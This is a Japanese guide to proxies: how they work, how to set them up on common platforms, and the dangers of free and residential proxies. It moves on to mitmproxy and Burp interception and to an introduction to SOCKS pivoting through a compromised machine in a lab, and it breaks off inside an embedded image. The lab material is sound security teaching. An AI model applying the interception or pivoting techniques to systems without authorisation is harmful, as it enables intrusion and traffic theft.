---
title: プロキシとは？仕組み・設定方法と攻撃での使い方を解説
description: プロキシの仕組みと Windows・Android・iPhoneでの設定方法を解説。無料プロキシの実態と、SOCKS5・ピボッティングによる攻撃の例も紹介します。
image: /proxy.webp
draft: false
date: 2027-01-01
categories:
  - guides-resources
subcategories:
  - concetti
tags:
  - proxy
  - socks5
  - pivoting
  - tunneling
  - mitmproxy
slug: proxy-guide
keyword: プロキシ
ai_label: translated
---
**プロキシ**とは、あなたとインターネットの間に立つコンピューターです。あなたはリクエストをプロキシに送り、プロキシがそれをサイトに転送して、返ってきた応答をあなたに戻します。サイトに見えるのは、あなたのIPアドレスではなくプロキシのIPアドレスです。**VPNとは違います**。多くの場合は1つのプログラムだけを対象とし、通信を自動で暗号化するわけではありません。また、運営者は少なくとも、どのサイトを開いたかを見ることができます。ここでは、設定方法、無料のものに潜むリスク、そして攻撃での使われ方（Burp、SOCKS、ピボッティング、セッションの窃取）を説明します。

## プロキシとは何ですか？

プロキシは英語で「代理人」を意味し、あなたの代わりに相手と話す役割を持ちます。情報分野では、プロキシサーバーがあなたに代わってサイトと通信します。「代理戦争」（proxy war）や、統計の「代理指標」のように比喩としても使われます。

![プロキシを経由するリクエスト](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDQxNiIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDvjgYLjgarjgZ8gfCDjg5fjg63jgq3jgrcgfCDjgrXjgqTjg4gmcXVvdDssICZxdW90OzEgJmd0OyAyIHwg44K144Kk44OI44Gu44Oa44O844K444GM44G744GX44GEJnF1b3Q7LCAmcXVvdDsyICZndDsgMyB8IOiHquWIhuOBrklQ44Ki44OJ44Os44K544KS5LuY44GR44Gm6KaB5rGC44GZ44KLJnF1b3Q7LCAmcXVvdDszICZndDsgMiB8IOODl+ODreOCreOCt+OBq+W/nOetlOOBmeOCiyZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCDjg5rjg7zjgrjjgpLjgYLjgarjgZ/jgavmuKHjgZkmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNDE2IiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSI3NSIgeDI9IjEwMS4zMzMiIHkyPSI0MDQiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iMjgwIiB5MT0iNzUiIHgyPSIyODAiIHkyPSI0MDQiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9Ijc1IiB4Mj0iNDU4LjY2NyIgeTI9IjQwNCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjYxLjU2NTkiIHk9Ijg5IiB3aWR0aD0iMjU4LjIwMiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIxMTEiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjEuIOOCteOCpOODiOOBruODmuODvOOCuOOBjOOBu+OBl+OBhDwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjEzOCIgeDI9IjI3NiIgeTI9IjEzOCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjExLjE1IiB5PSIxNjIiIHdpZHRoPSIzMTYuMzY3IiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjE4NCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4g6Ieq5YiG44GuSVDjgqLjg4njg6zjgrnjgpLku5jjgZHjgabopoHmsYI8L3RleHQ+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iMjA3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj7jgZnjgos8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjIzNCIgeDI9IjQ1NC42NjciIHkyPSIyMzQiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjI1OS40OTMiIHk9IjI1OCIgd2lkdGg9IjIxOS42ODIiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iMjgwIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiDjg5fjg63jgq3jgrfjgavlv5znrZTjgZnjgos8L3RleHQ+CiAgPGxpbmUgeDE9IjQ1OC42NjciIHkxPSIzMDciIHgyPSIyODQiIHkyPSIzMDciIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjcxLjE5NTkiIHk9IjMzMSIgd2lkdGg9IjIzOC45NDIiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMzUzIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj40LiDjg5rjg7zjgrjjgpLjgYLjgarjgZ/jgavmuKHjgZk8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjM4MCIgeDI9IjEwNS4zMzMiIHkyPSIzODAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjEwMS4zMzMiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPuOBguOBquOBnzwvdGV4dD4KICA8cmVjdCB4PSIxOTguNjY3IiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+44OX44Ot44Kt44K3PC90ZXh0PgogIDxyZWN0IHg9IjM3Ny4zMzMiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDU4LjY2NyIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+44K144Kk44OIPC90ZXh0Pgo8L3N2Zz4K)

用途はさまざまです:

- **会社と学校:** サイトのブロック、閲覧履歴の記録、ダウンロードしたファイルのチェック。
- **所在地:** 別の国から見たときのサイトの表示を確認する。
- **速度:** よく要求されるページのコピーを保存しておく（キャッシュ）。
- **Webサイト:** サーバーの前に置いて、アクセスを振り分けたり、HTTPSを処理したりする。
- **セキュリティテスト:** リクエストを止めて書き換え、アプリケーションの反応を確認する。
- **攻撃:** どこから接続しているかを隠したり、乗っ取ったコンピューターを経由して内部ネットワークに入ったりする。

### 運営者には何が見えるか

| 通信 | プロキシから見えるもの |
| --- | --- |
| HTTPのサイト | すべて：ページ、フォーム、Cookie、パスワード。応答を書き換えることもできる |
| HTTPSのサイト | サイト名、時刻、データ量。内容は見えない |
| 自分の機器にインストールした独自の証明書によるHTTPS | 最初のケースと同じく、すべて見える |

一番下の行がもっとも重要です。サービスがプロキシを使うために**証明書**のインストールを求めてきた場合、暗号化された通信を開く権限を渡すことになります。管理された会社のパソコンや検証用のラボでは普通のことです。無料サービスでは違います。

## プロキシサーバーの種類

| 種類 | 設置場所 | 用途 |
| --- | --- | --- |
| **フォワードプロキシ** | 閲覧するユーザーの前 | 典型的なプロキシ。ユーザーに代わってインターネットへ出ていく |
| **リバースプロキシ** | サーバーの前 | 訪問を受け付け、背後のサーバーへ振り分ける |
| **透過プロキシ** | ネットワーク上 | 設定しなくても通信を横取りする |
| **Webプロキシ** | ウェブページ上 | アドレスを入力すると、そのページの中でサイトが開く |
| **SOCKS5プロキシ** | プログラムまたはサーバー上 | Webページだけでなく、あらゆる種類の接続を中継する |
| **住宅用プロキシ（レジデンシャルプロキシ）** | 一般家庭 | 一般ユーザーの回線から出るので、普通の訪問者に見える |
| **データセンタープロキシ** | レンタルしたサーバー | 速くて安いが、アドレスは簡単に判別される |

販売業者は「匿名」や「高匿名（elite）」のプロキシについても語ります。違いはヘッダー、つまりリクエストに付随する行にあります。プロキシは `Via` ヘッダーで自分の存在を明かし、あなたのアドレスを `X-Forwarded-For` に書き込むことがあります。匿名型はあなたのアドレスを書かず、高匿名型はプロキシを使っていることすら書きません。それでも、あなたのことを知っているのはプロキシ自身です。

### HTTPかSOCKS5か

**HTTPプロキシ**はWebを理解します。HTTPSのサイトに対しては `CONNECT` のコマンドを受け取り、サーバーへのトンネルを開きます。**SOCKS5プロキシ**は運んでいるものの中身を見ません。ブラウザ、SSH、メール、スキャンに使えます。どちらも、使っているプログラムがすでに行っていない限り、あなたとプロキシの間の区間は暗号化しません。

SOCKS5には、多くの人が見落とす点があります。**サイト名をアドレスに変換するのは誰か**という点です。`curl` でそれがよくわかります。

```bash
# 名前は自分のコンピューターで解決される：DNSを管理している者がそれを見る
curl --socks5 127.0.0.1:1080 http://intranet.example/
# 名前はプロキシで解決される：自分のコンピューターからは外に出ない
curl --socks5-hostname 127.0.0.1:1080 http://intranet.example/
```

存在しない名前で試したところ、1つ目のコマンドはプロキシに触れることなくすぐ止まりました。2つ目では、エラーが向こう側のサーバーに現れました。Firefoxでは同じ選択が、**SOCKS v5 を使用するときは DNS もプロキシーを使用する**のチェックボックスになります。

## プロキシ、VPN、Torの違い

| 質問 | プロキシ | VPN | Tor |
| --- | --- | --- | --- |
| 何が通る？ | 通常は1つのプログラム | デバイス全体 | Torブラウザや設定したプログラム |
| サーバーまでの区間を暗号化するか？ | それだけでは暗号化しない | はい | はい、多層で |
| あなたが誰でどこへ行くか知っているのは？ | プロキシの運営者 | VPNの運営者 | 単独のノードでは分からない |
| 速度 | サーバーが良ければ速い | 速い | 遅い |
| 選ぶ場面 | テスト、アプリ、社内ネットワーク | 公衆Wi-Fi、職場へのアクセス | サイトに対する匿名性 |

1つのプログラムだけを別のアドレスから出したいなら**プロキシ**を選びます。信頼できないネットワーク上で全トラフィックを保護したいならVPNを選びます。サービス提供者を含め、誰にもサイトとのつながりを知られたくないなら**Tor**を選びます。仕組みは[ダークウェブ](/ja/articles/dark-web/)のガイドで説明しています。

3つのどれも、アカウントでログインしていれば正体を隠せません。Cookie、ログイン情報、ブラウザの特徴は、IPアドレスが変わった後でもあなたを識別します。

## 無料のプロキシサイト：仕組みとリスク

**Webプロキシ**（プロキシサイト、オンラインプロキシ）は、入力欄が1つあるページです。アドレスを入れるとサイトがその中で開きます。何もインストールしなくてよく、別の国から公開ページを見るだけなら十分なこともあります。ただし限界はすぐに来ます。動画が再生されない、ログインできない、「ロボットではありません」の確認が何度も出る、といった具合です。

リスクは仕組みにあります。ページを取得して書き換えるのは**プロキシ自身**で、その後であなたに送られます。つまり、HTTPSサイトのフォームに入力した内容も読めてしまう可能性があります。暗号化された接続はプロキシのサーバーで終わるからです。

**無料プロキシ**のリストは別物です。設定に入力するアドレスとポートが並んでいるだけです。ある研究者グループは、これを30か月間、毎日テストしました。11のリストから集めた640,600を超える無料プロキシのうち:

- **34.5%** だけが、少なくとも一度は動作しました。
- **16,923**件がページの内容を書き換えていました。
- **42,206**件はMikroTikのルーターで動いているように見えました。持ち主が共有していることに気づいていない機器かもしれません。

**一番良い無料プロキシは？** 自分で管理するもの、たとえば `ssh -D` を使って自分のサーバーに立てたものです。または、名前、所在地、わかりやすいプライバシーポリシーを持つプロバイダーの無料プランです。リストにある匿名のアドレスは決して使わないでください。どうしても使う必要があるなら、アカウントにログインせず、HTTPSのサイトだけで、証明書やプログラムをインストールせずに使ってください。ブラウザが証明書は無効だと警告したら、閉じてください。

### 住宅用プロキシ：出口が誰かの家になるとき

**住宅用プロキシ**は、家庭の回線のアドレスを売ります。わずかな報酬と引き換えに承諾する人もいます。しかし多くの人は知りません。コードは無料アプリ、無料VPN、あるいは購入時にすでに感染していたテレビ用ボックスの中に入っています。

2026年1月、Googleはこうしたネットワークの1つ、**IPIDEA**への対策を実施し、そのコードが組み込まれたAndroidアプリを600以上確認しました。このようなネットワークに巻き込まれた場合の被害は現実的です。見知らぬ人の行為があなたのアドレスから発信され、あなたの機器が自宅ネットワークへの入口になってしまいます。

「未使用の帯域」への支払いをうたうアプリや、すべての動画が無料で見られるというボックスには注意してください。

### プロキシを使えば、ブロックされたサイトを開けますか？

場合によっては開けます。ブロックがアドレスかDNSだけを見ている場合です。しかし多くの場合はそうではありません。動画プラットフォーム、ゲーム、ストリーミングサービスはプロキシのアドレスを認識して拒否します。学校や会社のネットワークでフィルターを回避すると、規則違反になることがあります。また、違法なコンテンツは、プロキシ越しに見ても違法のままです。

### YouTubeではプロキシは機能しますか？

場合によっては機能しますが、明確な制限が2つあります。1つ目は速度です。YouTubeは1080pのHD動画に対して[継続して5 Mbpsを推奨](https://support.google.com/youtube/answer/3037019)しています。プロキシを使うと、そのデータはすべてプロキシのサーバーを通ります。動画が止まる場合は画質を下げてください。480pなら1.1 Mbpsで足ります。

2つ目は共有されたアドレスです。ネットワークから自動化されたように見えるトラフィックが届くと、Googleは検索で[reCAPTCHA](https://support.google.com/websearch/answer/86640)を要求することがあります。Googleは、VPNでも同じことが起きると述べています。

WebプロキシからGoogleアカウントにログインしないでください。ページを書き換えるのはプロキシなので、パスワードも読まれるおそれがあります。

## プロキシの設定方法

プロキシを設定するには2つの情報が必要です。**アドレス**（またはホスト名）と**ポート**で、たとえば `proxy.example` と `8080` のような値です。これはネットワーク管理者かサービスが提供します。`.pac` で終わるアドレスが示されている場合は、プロキシを自動で選ぶスクリプトです。自動構成スクリプトの項目に入れてください。

### Windowsでのプロキシ設定

1. **設定**、**ネットワークとインターネット**、**プロキシ**を開きます。
2. **手動プロキシ セットアップ**で、**プロキシ サーバーを使う**の横にある**セットアップ**を選びます。
3. スイッチをオンにし、アドレスとポートを入力して、**保存**を押します。
4. プロキシを使わずに開きたいサイトがある場合は、セミコロンで区切って例外に入れます。

VPN接続には独自のプロキシ設定があります。[Microsoftのガイド](https://support.microsoft.com/ja-jp/windows/usare-un-server-proxy-in-windows-03096c53-0554-4ffe-b6ab-8b1deee8dae1)にあるとおりです。ターミナルでは次のように確認します:

```powershell
# ユーザーのプロキシ：ProxyEnableが0ならオフ
Get-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Internet Settings" -Name "ProxyEnable"
# 設定に書かれたアドレスとポート
Get-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Internet Settings" -Name "ProxyServer"
# WinHTTPを使うプログラムのプロキシ。これは別の設定である
netsh winhttp show proxy
```

### Androidでのプロキシ設定

1. **設定**、**ネットワークとインターネット**、**インターネット**を開きます。
2. 接続中のWi-Fiネットワークをタップします。**ネットワークの詳細**が開きます。次に**変更**を選びます。
3. **詳細設定**を開き、**プロキシ**を見つけて**手動**を選びます。
4. **プロキシのホスト名**と**プロキシポート**を入力して保存します。

これはカスタマイズなしのAndroidの名称です。機種によって変わっていることがあるので、その場合は設定で「プロキシ」を検索してください。Androidは、ブラウザがプロキシを使うこと、そして**他のアプリがそれを無視する可能性がある**ことを警告します。

### iPhoneでのプロキシ設定

1. **設定**、**Wi-Fi**を開きます。
2. 接続中のネットワークの横にある **(i)** をタップします。
3. プロキシを設定する項目までスクロールし、手動モードに切り替えます。
4. サーバーとポートを入力して保存します。

ここでも、その1つのネットワークにだけ有効です。モバイル通信では、プロキシは使われません。

### ブラウザとMacでのプロキシ設定

**Chrome**は通常、システムのプロキシに従います。**Firefox**は独自のプロキシを持つことができます。設定の**一般**パネルで、ネットワークの項目を探し、**手動でプロキシーを設定する**を選んでください。テストに便利なのはそのためです。コンピューターの他の部分は通常どおり外に出られます。

**Mac**では、**システム設定**、**ネットワーク**を開き、サービスを選んで、**詳細**、**プロキシ**の順に進みます。

Chromeは起動時にプロキシを指定することもできます。別のプロファイルを使うときに便利です:

```bash
# ローカルのSOCKS5プロキシを経由して出る別のプロファイル
google-chrome --user-data-dir=/tmp/proxy-profile --proxy-server="socks5://127.0.0.1:1080"
```

### Linuxでのターミナルからのプロキシ設定

```bash
# 1つのコマンドだけに適用
curl -x http://proxy.example:8080 http://example.com/
# このターミナルウィンドウで、これらの変数を読むすべてのプログラム
export http_proxy=http://proxy.example:8080
export https_proxy=http://proxy.example:8080
# プロキシを使わずに到達するアドレス
export no_proxy=localhost,127.0.0.1
# すべて止める
unset http_proxy https_proxy no_proxy
```

`curl` が設定したプロキシを無視するように見えたら、`no_proxy` を確認してください。今回の検証では、そのリストに含まれるアドレスは、コマンドで指定したプロキシがあっても直接接続されていました。`curl --noproxy ''` でその除外リストを解除します。

### プロキシを解除する方法と注意点

同じ画面に戻り、スイッチをオフにしてください。Androidでは**なし**を選びます。iPhoneでは、オンにしたのと同じ項目でオフにします。Firefoxでは**プロキシーを使用しない**を選びます。ブラウザが「プロキシサーバーに接続できません」と表示する場合、たいてい設定に古いアドレスが残っています。

自分で設定した覚えのないプロキシが家のコンピューターにあったら、真剣に受け止めてください。マルウェアの中には、自分のプログラムを経由させるためにプロキシを設定するものがあります。プロキシを無効にし、最近インストールしたプログラムと拡張機能を確認し、スキャンを実行して、知らない証明書が追加されていないか調べてください。自動的に再び有効になるなら、何かがそれを戻しています。会社のコンピューターなら、これは普通のことです。触る前に必ず確認してください。

## インターセプトプロキシ：Burp Suiteとmitmproxy

ここから先は、自分のシステムか、書面による許可を得たシステムでのみ作業してください。ここに示す出力は、当社の隔離された検証環境で取得したものです。バージョンは必要な箇所で示しています。

**インターセプトプロキシ**は、ブラウザと検証対象のアプリケーションの間に位置します。すべてのリクエストを止め、平文で表示し、送信前に書き換えさせてくれます。ページだけで行われたチェックが何も守っていないことを確認するのに、最も速い方法です。ブラウザ側のチェックを通過したあとで、価格、識別子、権限を変えるだけで十分です。

- [Burp Suite](/ja/articles/burp-suite/)は`127.0.0.1:8080`で待ち受け、Webアプリケーション向けの最も充実したインターフェースを持ちます。
- OWASP ZAPは無償で、オープンソースです。
- mitmproxyはターミナルで動作し、Pythonのスクリプトで操作します。

```bash
# ポート8080の通常のプロキシ。リクエストを出力する
mitmdump -p 8080
# すべての通信を、後で開くファイルに保存する
mitmdump -p 8080 -w traffic.mitm
# クライアントを設定せず、1台のサーバーの前に置く
mitmdump -p 8082 --mode reverse:http://127.0.0.1:9000
# 同じコンピューター上の1つのプログラムだけを捕捉する
mitmproxy --mode local:curl
```

### HTTPSでエラーが出る理由と解決方法

HTTPSを読むために、プロキシは各サイトについて偽の証明書をその場で作成します。クライアントは、それに署名した認証局を信頼するまで拒否します。ここでは `curl` とmitmproxy 12.3.2で次のことを確認しました:

```text
curl: (60) SSL certificate problem: unable to get local issuer certificate
```

プロキシのウィンドウにも、反対側から見た同じ内容が表示されました:

```text
Client TLS handshake failed. The client does not trust the proxy's certificate for localhost (tlsv1 alert unknown ca)
```

プロキシの証明書を指定すると、リクエストは通ります。このとき、サイトの証明書を発行する側はmitmproxyになります:

```bash
# このコマンドに対してだけ、mitmproxyの証明書を信頼する
curl -v -x http://127.0.0.1:8081 --cacert ~/.mitmproxy/mitmproxy-ca-cert.pem https://localhost:8443/
```

テスト用の電話機でWi-Fiのプロキシを設定し、`mitm.it` を開いて証明書をダウンロードします。iPhoneでは、さらに**設定**、**一般**、**情報**、**証明書信頼設定**で完全な信頼を有効にする必要があります。すべての手順は[mitmproxyのドキュメント](https://docs.mitmproxy.org/stable/concepts/certificates/)にあります。

ブラウザは動くのにアプリが動かない場合、典型的な理由は3つです。アプリがプロキシを無視している、ユーザーが追加した証明書を信頼しない、または**証明書ピンニング**（事前に選んだ証明書だけを受け入れる）を使っている。あなたのプロキシとの通信をこの段階で拒否するアプリは、その点では正しく作られています。

> テストで使った証明書は、作業が終わったら削除してください。そのプロキシの秘密鍵を盗まれると、あなたの機器に対して、どんなサイトにもなりすませてしまいます。

## SOCKSプロキシとピボッティング：内部ネットワークに入る

**ピボッティング**とは、乗っ取ったコンピューターを、外から届かないネットワークへの足がかりとして使うことです。今回の検証環境には3台のマシンがあります:

| マシン | アドレス | 到達できる範囲 |
| --- | --- | --- |
| 攻撃者 | `10.10.14.5` | ピボットのみ |
| ピボット | `10.10.14.20` と `172.16.5.1` | 両方のネットワーク |
| 内部サーバー | `172.16.5.10` | 内部ネットワークのみ |

攻撃者のマシンからは、内部サーバーは応答しません。以下のどの技術を使っても、到達可能になります。

![ピボット経由のSOCKSプロキシ](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDUzNSIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDvmlLvmkoPogIUgfCDjg5Tjg5zjg4Pjg4ggfCDlhoXpg6jjgrXjg7zjg5Djg7wmcXVvdDssICZxdW90OyEgMSAmZ3Q7IDIgfCDjg4jjg7Pjg43jg6vjgajjg63jg7zjgqvjg6vjga5TT0NLU+ODl+ODreOCreOCt+OCkumWi+OBjyZxdW90OywgJnF1b3Q7ISAxICZndDsgMiB8IOWGhemDqOOCteODvOODkOODvOOBruODmuODvOOCuOOCkuimgeaxguOBmeOCiyZxdW90OywgJnF1b3Q7ISAyICZndDsgMyB8IOWGhemDqOODjeODg+ODiOODr+ODvOOCr+OBi+OCieaOpee2muOBmeOCiyZxdW90OywgJnF1b3Q7MyAmZ3Q7IDIgfCDjg5Tjg5zjg4Pjg4jjgavlv5znrZTjgZnjgosmcXVvdDssICZxdW90OzIgJmd0OyAxIHwg5b+c562U44GM44OI44Oz44ON44Or44KS5oi744KLJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjUzNSIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iNzUiIHgyPSIxMDEuMzMzIiB5Mj0iNTIzIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjI4MCIgeTE9Ijc1IiB4Mj0iMjgwIiB5Mj0iNTIzIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjQ1OC42NjciIHkxPSI3NSIgeDI9IjQ1OC42NjciIHkyPSI1MjMiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8cmVjdCB4PSI3MS4xOTU5IiB5PSI4OSIgd2lkdGg9IjIzOC45NDIiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMTExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4xLiDjg4jjg7Pjg43jg6vjgajjg63jg7zjgqvjg6vjga48L3RleHQ+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMTM0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj5TT0NLU+ODl+ODreOCreOCt+OCkumWi+OBjzwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjE2MSIgeDI9IjI3NiIgeTI9IjE2MSIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3dSZWQpIi8+CiAgPHJlY3QgeD0iNDIuMzA1OSIgeT0iMTg1IiB3aWR0aD0iMjk2LjcyMiIgaGVpZ2h0PSI1OCIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIyMDciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPjIuIOWGhemDqOOCteODvOODkOODvOOBruODmuODvOOCuOOCkuimgeaxgjwvdGV4dD4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIyMzAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPuOBmeOCizwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjI1NyIgeDI9IjI3NiIgeTI9IjI1NyIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3dSZWQpIi8+CiAgPHJlY3QgeD0iMjIwLjk3MyIgeT0iMjgxIiB3aWR0aD0iMjk2LjcyMiIgaG